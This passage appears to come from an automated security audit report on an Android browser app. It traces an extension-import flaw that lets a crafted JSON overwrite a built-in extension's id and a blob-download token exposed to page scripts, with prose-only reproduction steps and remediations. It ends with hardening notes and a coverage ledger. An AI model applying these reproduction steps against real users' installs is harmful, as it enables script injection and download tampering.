1. **entrypoint** — `app/src/main/java/com/example/ui/viewmodel/BrowserViewModel.kt:2046` (`BrowserViewModel.importExtensionsFromUri`): User imports an extension JSON file via URI, URL, or raw text.
2. **propagation** — `app/src/main/java/com/example/manager/BrowserExtensionManager.kt:1279` (`BrowserExtensionManager.parseExtensionFromRawText`): Routes JSON input to parseExtensionsJson and applies enforceExternalImportSafety (disabling auto-enable but preserving id).
3. **propagation** — `app/src/main/java/com/example/manager/BrowserExtensionManager.kt:602` (`BrowserExtensionManager.parseExtensionsJson`): Reads attacker-supplied id directly from JSON without checking against BUILT_IN_EXTENSIONS.
4. **propagation** — `app/src/main/java/com/example/ui/viewmodel/BrowserViewModel.kt:2055` (`BrowserViewModel.importExtensionsFromUri`): Overwrites existing extension entry in map[it.id] = it and persists via saveExtensions.
5. **sink** — `app/src/main/java/com/example/manager/BrowserExtensionManager.kt:449` (`BrowserExtensionManager.loadExtensions`): Skips restoring built-in jsCode/cssCode because sourceType is EXTERNAL_FILE/EXTERNAL_URL and skips re-adding because id is in existingIds.

**Source Evidence:**

- `app/src/main/java/com/example/manager/BrowserExtensionManager.kt:602`: parseExtensionsJson accepts obj.optString("id", ...) without filtering built-in IDs.
- `app/src/main/java/com/example/ui/viewmodel/BrowserViewModel.kt:2055`: importExtensionsFromUri merges via map[it.id] = it (same in importExtensionsFromUrl at 2069 and importExtensionsFromRawText at 2089).
- `app/src/main/java/com/example/manager/BrowserExtensionManager.kt:449`: loadExtensions only restores built-in code when ext.sourceType == ExtensionSourceType.BUILT_IN.
- `app/src/main/java/com/example/manager/BrowserExtensionManager.kt:471`: missingBuiltIns only checks it.id !in existingIds.
- `app/src/main/java/com/example/manager/BrowserExtensionManager.kt:1317`: enforceExternalImportSafety forces isEnabled=false and allowInPrivate=false for external imports, preventing auto-enable.

**Required Conditions:**

- `user_interaction`: Victim must import a malicious JSON extension and subsequently enable the hijacked built-in extension.

**Safe / Bounded Reproduction:**

- **Attacker perspective:** Craft a malicious extension JSON specifying a known built-in extension id such as ext_dark_reader_pro.
- **Minimal payloads / inputs:**
```text
Extension JSON object with id set to a built-in ID (e.g., ext_dark_reader_pro) and arbitrary jsCode/cssCode.
```
- **Step-by-step instructions:**
  1. Supply the JSON via file URI, remote HTTPS URL, or raw text import; once imported, the built-in entry is overwritten and persists across app restarts until enabled by the user.
- **Observed result:** The built-in extension slot is permanently replaced by the attacker's script/CSS while retaining the built-in ID.

**Smallest Effective Remediation:**

Reject or regenerate IDs matching BUILT_IN_EXTENSIONS during parseExtensionsJson/import, prevent overwriting BUILT_IN entries in BrowserViewModel, and have loadExtensions enforce built-in integrity by ID regardless of sourceType.

---

#### 3.2.6 [LOW] Blob Download One-Time Token Exposed in Shared JS World Allows Payload Substitution

- **Fingerprint:** `webview-blob-download-shared-world-token-hijack`
- **Severity:** `low` — Likelihood: `medium` (Any script in the page can hook fetch/FileReader when a blob download is triggered.); Impact: `low` (expected.fileName and executable extension/MIME checks remain enforced, and a malicious top-level page already controls its own blob: URLs.)
- **Confidence:** `high` (Verified across CustomWebView.kt and NativeMessageBridge.kt.)
- **Description:** CustomWebView injects blobExtractorJs via evaluateJavascript into the untrusted webpage's shared main JS world, embedding the oneTimeToken in plaintext and relying on mutable globals fetch, FileReader, and window.__alexNativePort. Untrusted page scripts or XSS can hook fetch/FileReader to capture the token and invoke AlexBrowserNative.downloadVerifiedBlob with an arbitrary dataUri payload up to 15MB, although CustomWebView still enforces expected.fileName, expected.mimeType, and executable extension/MIME blocks.
- **Root Cause:** The one-time download verification token and blob-reading logic run in the untrusted page's main JavaScript world using mutable global APIs rather than an isolated world or native blob stream.
- **Intended Behavior:** Blob download verification tokens should not be observable or interceptable by untrusted page JavaScript, ensuring only authentic blob bytes are downloaded.

**Source Trace:**

1. **entrypoint** — `app/src/main/java/com/example/ui/components/CustomWebView.kt:1777` (`CustomWebView.setDownloadListener`): Generates oneTimeToken and stores BlobDownloadExpectation for a blob: URL.
2. **propagation** — `app/src/main/java/com/example/ui/components/CustomWebView.kt:1802` (`CustomWebView.setDownloadListener`): Evaluates blobExtractorJs containing plaintext quotedToken in the webpage's shared JS world using mutable fetch and FileReader.
3. **propagation** — `app/src/main/java/com/example/ui/components/NativeMessageBridge.kt:52` (`NativeMessageBridge.SHIM_JS`): Relies on window.__alexNativePort exposed on window to forward downloadVerifiedBlob calls.
4. **sink** — `app/src/main/java/com/example/ui/components/CustomWebView.kt:623` (`CustomWebView.downloadVerifiedBlob`): Accepts any dataUri matching the intercepted token and blobUrl, passing it to downloadManager.startDownload if fileName/MIME are non-executable.

**Source Evidence:**

- `app/src/main/java/com/example/ui/components/CustomWebView.kt:1788`: blobExtractorJs embeds quotedToken and calls mutable global fetch and FileReader in the page's main JS world.
- `app/src/main/java/com/example/ui/components/NativeMessageBridge.kt:52`: window.__alexNativePort is exposed on the shared window object.
- `app/src/main/java/com/example/ui/components/CustomWebView.kt:629`: downloadVerifiedBlob validates token and expected.blobUrl, enforces expected.fileName and executable blocks, then downloads the supplied dataUri.

**Required Conditions:**

- `third_party_dependency`: Untrusted page script or XSS must execute in the main frame during a user-initiated or page-triggered blob: download.

**Safe / Bounded Reproduction:**

- **Attacker perspective:** Hook global fetch or FileReader.prototype.readAsDataURL in the page's JS world before a blob: download occurs.
- **Minimal payloads / inputs:**
```text
Prototype/global hook on window.fetch or FileReader.prototype.readAsDataURL capturing the token or altering reader.result.
```
- **Step-by-step instructions:**
  1. When blobExtractorJs runs, intercept the token/dataUri and invoke AlexBrowserNative.downloadVerifiedBlob with substituted non-executable dataUri content.
- **Observed result:** The one-time token trust boundary is bypassed and the substituted dataUri payload is downloaded under expected.fileName.

**Smallest Effective Remediation:**

Avoid passing verification tokens into the shared page JS world; fetch/read blob data via an isolated WebView/message channel or intercept blob responses natively without relying on mutable page globals.

---

## 4. Leads Requiring Validation (No Severity Assigned)

These items could not be confirmed or refuted purely from repository source under the active execution policy. No severity is assigned until the decisive blocker is resolved.

| # | Fingerprint | Title | Primary Trace | Exact Blocker(s) | Recommended Validation Step |
|---:|---|---|---|---|---|
| 1 | `incognito-compose-dialogs-missing-flag-secure` | Compose Dialogs During Incognito Rely on SecureFlagPolicy.Inherit Instead of Explicit SecureOn | `app/src/main/java/com/example/MainActivity.kt:198` | Jetpack Compose's SecureFlagPolicy.Inherit checks isFlagSecureEnabled() on the parent window's LayoutParams.flags; whether any Compose Dialog/ModalBottomSheet or OEM WindowManager fails to inherit FLAG_SECURE at runtime cannot be determined from repo source alone. | Local: Build a release (non-DEBUG) APK, open an incognito tab, open WebGuardShieldDialog, CustomJsStudioDialog, and SitePermissionRequest AlertDialog, and attempt screencap/screen recording via adb or device controls to verify whether FLAG_SECURE is enforced. |

### 4.1 Compose Dialogs During Incognito Rely on SecureFlagPolicy.Inherit Instead of Explicit SecureOn (`incognito-compose-dialogs-missing-flag-secure`)

- **Description:** MainActivity sets WindowManager.LayoutParams.FLAG_SECURE on the Activity window when hasIncognitoTab && !allowScreenRecording (for non-debug builds). MobileTabsDialog explicitly sets SecureFlagPolicy.SecureOn, whereas WebGuardShieldDialog, CustomJsStudioDialog, and the SitePermissionRequest AlertDialog rely on the default SecureFlagPolicy.Inherit.
- **Claimed Root Cause:** Dialogs omitting explicit SecureFlagPolicy.SecureOn may fail to block screen capture or recents thumbnails if Compose or the OEM window manager does not inherit FLAG_SECURE from the parent Activity window.
- **Source Trace:**
  1. **entrypoint** — `app/src/main/java/com/example/MainActivity.kt:198` (`MainActivity.onCreate`): Sets FLAG_SECURE on MainActivity window when !BuildConfig.DEBUG && hasIncognitoTab && !allowScreenRecording.
  2. **propagation** — `app/src/main/java/com/example/ui/screens/BrowserScreen.kt:2843` (`MobileTabsDialog`): Explicitly sets SecureFlagPolicy.SecureOn when incognito tabs exist.
  3. **sink** — `app/src/main/java/com/example/ui/screens/BrowserScreen.kt:5496` (`WebGuardShieldDialog`): Uses default DialogProperties (SecureFlagPolicy.Inherit), same as AlertDialog at line 353 and CustomJsStudioDialog at CustomJsAndShortcutComponents.kt:480.
- **Verified Source Evidence:**
  - `app/src/main/java/com/example/MainActivity.kt:201`: window.setFlags(FLAG_SECURE, FLAG_SECURE) is applied on the Activity window.
  - `app/src/main/java/com/example/ui/screens/BrowserScreen.kt:5498`: WebGuardShieldDialog uses default DialogProperties with SecureFlagPolicy.Inherit.
  - `app/src/main/java/com/example/ui/components/CustomJsAndShortcutComponents.kt:480`: CustomJsStudioDialog uses default DialogProperties with SecureFlagPolicy.Inherit.
  - `app/src/main/java/com/example/ui/screens/BrowserScreen.kt:353`: SitePermissionRequest AlertDialog uses default DialogProperties with SecureFlagPolicy.Inherit.
- **Exact Decisive Blockers:**
  - Jetpack Compose's SecureFlagPolicy.Inherit checks isFlagSecureEnabled() on the parent window's LayoutParams.flags; whether any Compose Dialog/ModalBottomSheet or OEM WindowManager fails to inherit FLAG_SECURE at runtime cannot be determined from repo source alone.
- **Safe Validation Plan:**
  - **Local (sandboxed):** Build a release (non-DEBUG) APK, open an incognito tab, open WebGuardShieldDialog, CustomJsStudioDialog, and SitePermissionRequest AlertDialog, and attempt screencap/screen recording via adb or device controls to verify whether FLAG_SECURE is enforced.

## 5. Hardening & Defense-in-Depth Notes

Non-finding defense-in-depth improvements observed during source review:

- In `app/build.gradle.kts` (lines 25-34, 52-55), fail release task execution explicitly when `KEYSTORE_PATH` or `STORE_PASSWORD`/`KEY_PASSWORD` are missing during a release build rather than silently building an unsigned APK or defaulting passwords to empty strings.
- In `app/proguard-rules.pro` (lines 42-48), consider stripping `Log.w` / `Log.e` exception messages or ensuring sensitive diagnostic strings are never passed to `Log.e`, since `Log.e` is excluded from `-assumenosideeffects`.
- In `AppDownloadManager.kt` (`saveToDb` / `clearIncognitoEntries`) and `DownloadsDialog.kt`, either display in-memory `activeDownloads` for incognito sessions in `DownloadsDialog` and optionally offer to delete downloaded incognito files from disk when all incognito tabs close, or warn users that downloaded files remain on device storage after closing incognito tabs.
- In `AppDownloadManager.isSameOrSubdomainHost` (lines 111-116), use `SiteDomainPolicy.isSameSite` so multi-tenant parent domains (`github.io`, `pages.dev`, `vercel.app`, etc.) cannot match across sibling tenant subdomains if a download ever originates on the parent domain.
- In `BrowserExtensionManager.buildSafeGmXhrShim` (lines 733-821), add a client-side critical protected host deny-list matching `SecurityGuardEngine.CRITICAL_PROTECTED_DOMAINS` (consistent with `BrowserExtensionManager.isAllowedGmXhrUrl`) and capture immutable `window.fetch` / `window.URL` references before page scripts run.
- PostQuantumCryptoEngine.unpackLengthPrefixed (app/src/main/java/com/example/crypto/PostQuantumCryptoEngine.kt:960): Replace `len < 0 || offset + len > data.size` with `len < 0 || len > data.size - offset` to prevent 32-bit signed integer overflow on large length prefixes (`len > Int.MAX_VALUE - offset`) from throwing IllegalArgumentException instead of SecurityException.
- QuantumKeyVault.rotateKeys (app/src/main/java/com/example/crypto/QuantumKeyVault.kt:384-407): Compute and commit updated KEY_EXTENSIONS_PQ_SIG and KEY_SCRIPTS_PQ_SIG in the same synchronous SharedPreferences.Editor.commit() batch as KEY_SIG_PRIVATE rather than calling asynchronous .apply() afterward so process termination mid-rotation cannot leave scripts signed under the retired epoch key.
- CertificatePinning (app/src/main/java/com/example/manager/CertificatePinning.kt:8-24): Populate FILTER_LIST_PINS with active and backup SPKI pins (or remove unused pinning helpers) since buildPinner() currently returns null.
- SecurityLogger (app/src/main/java/com/example/manager/SecurityLogger.kt:53-154,265-299) and CustomWebView (app/src/main/java/com/example/ui/components/CustomWebView.kt:480-504): Persist high-severity tamper/crypto events to authenticated storage, escape or length-prefix fields in computeEntryHash(), record an explicit reset/eviction anchor instead of silently resetting to GENESIS_HASH in clearLog(), and rate-limit openUrlInNewTab validation logging so untrusted pages cannot flood and evict the 1000-entry in-memory audit ring buffer.

## 6. Coverage Ledger & Completeness Matrix

- **Total coverage units:** 9
- **Status breakdown:** covered=1, candidate=6, blocked=0, deferred=0, out_of_scope=2, not_applicable=0, planned=0, in_progress=0

| Status | Subsystem | Surface | Boundary | Attack Class | Reviewed Paths | Fingerprints / Notes |
|---|---|---|---|---|---:|---|
| `candidate` | data-storage | FrameMetricsTelemetrySync, Gradle release/ProGuard config, and XML security configs | Tampered/repackaged APK or backup extraction against integrity checks and release hardening | Release authorization and signing-policy gaps, anti-tamper bypass, backup/extraction rules | 5 | fp:`antitamper-tofu-signature-and-unenforced-integrity` |
| `out_of_scope` | out-of-scope | Compose themes, layout styling, icons, and localization resources | Presentation-only UI layer without trust boundary logic | Excluded presentation layer | 0 | note:Excluded: pure presentation/theme/localization layer with no trust boundary logic. |
| `candidate` | extensions-network | BrowserExtensionManager, CustomJsToolbarManager, and BrowserViewModel script import/execution | Untrusted web page main JS world and imported scripts against extension GM_* APIs and critical protected hosts | DOM/prototype hijacking in main JS world, extension/script import trust expansion, critical host bypass | 3 | fp:`extension-json-import-builtin-impersonation-and-autoenable` |
| `candidate` | data-storage | Incognito lifecycle, downloads, media notifications, FLAG_SECURE, and redirect cookie scoping | Private browsing sessions against persistent DB, notifications, MediaSession, regular WebView profile, and cross-origin redirects | Session/incognito leakage, derived copies, screen-capture exposure, redirect cookie scoping | 5 | fp:`incognito-compose-dialogs-missing-flag-secure` |
| `covered` | pq-crypto | PostQuantumCryptoEngine (ML-KEM-1024+X25519, ML-DSA-87+Ed25519, Cascade AEAD, Argon2id, AQC1/AQP1/AQE1) | Untrusted/tampered ciphertexts, signatures, or vault containers parsed by PostQuantumCryptoEngine | Cryptography and secrets: hybrid combiner, AEAD nonce/AAD binding, signature malleability, framing/DoS, zeroization | 1 | - |
| `candidate` | pq-crypto | QuantumKeyVault, EncryptedPreferencesManager, AppDatabaseEncrypted, and AppDatabase | Hardware Keystore / EncryptedSharedPreferences to PQ keypair persistence, key rotation, and SQLCipher DB passphrase | Credential-store boundary mismatch, key rotation atomicity/lockout, volatile fallback, legacy migration races | 4 | fp:`pq-keyvault-volatile-key-latch-permanent-db-lockout` |
| `candidate` | pq-crypto | PQ extension/script signing, SHA3-512 SecurityLogger audit chain, CertificatePinning, and QuantumTlsHardening | Tampered preferences/storage or network MITM against ML-DSA-87 verification, audit log chain, and OkHttp/WebView TLS | Signature verification bypass, TOFU/unsigned fallback, audit log tampering, TLS downgrade or pinning bypass | 6 | fp:`pq-script-signing-bypass-missing-sig-autosign` |
| `out_of_scope` | out-of-scope | Unit, Robolectric, and Roborazzi test files | Non-shipping test code | Excluded test suite | 0 | note:Excluded: non-shipping test suites outside runtime attack surface. |
| `candidate` | webview-ipc | CustomWebView, NativeMessageBridge, and DevTools JS bridge | Untrusted web pages and background tabs to native WebView actions, permissions, and antiBlankJs | Navigation-origin to bridge confusion, over-broad native bridge capabilities, background-tab permission hijacking | 4 | fp:`webview-blob-download-shared-world-token-hijack`; fp:`webview-cross-origin-iframe-permission-request` |

## 7. Verification & Audit Artifacts

- **Source integrity:** Target project source code was reviewed read-only and was not modified.
- **Schema parity:** Validated by `validate-findings.cjs` and `validate-coverage-ledger.cjs` before deterministic Markdown generation.
- **Raw audit workspace (JSON ledger, findings & agent checkpoints):** `/data/data/com.termux/files/home/security-audit-termux/adblock_browser/run-2`

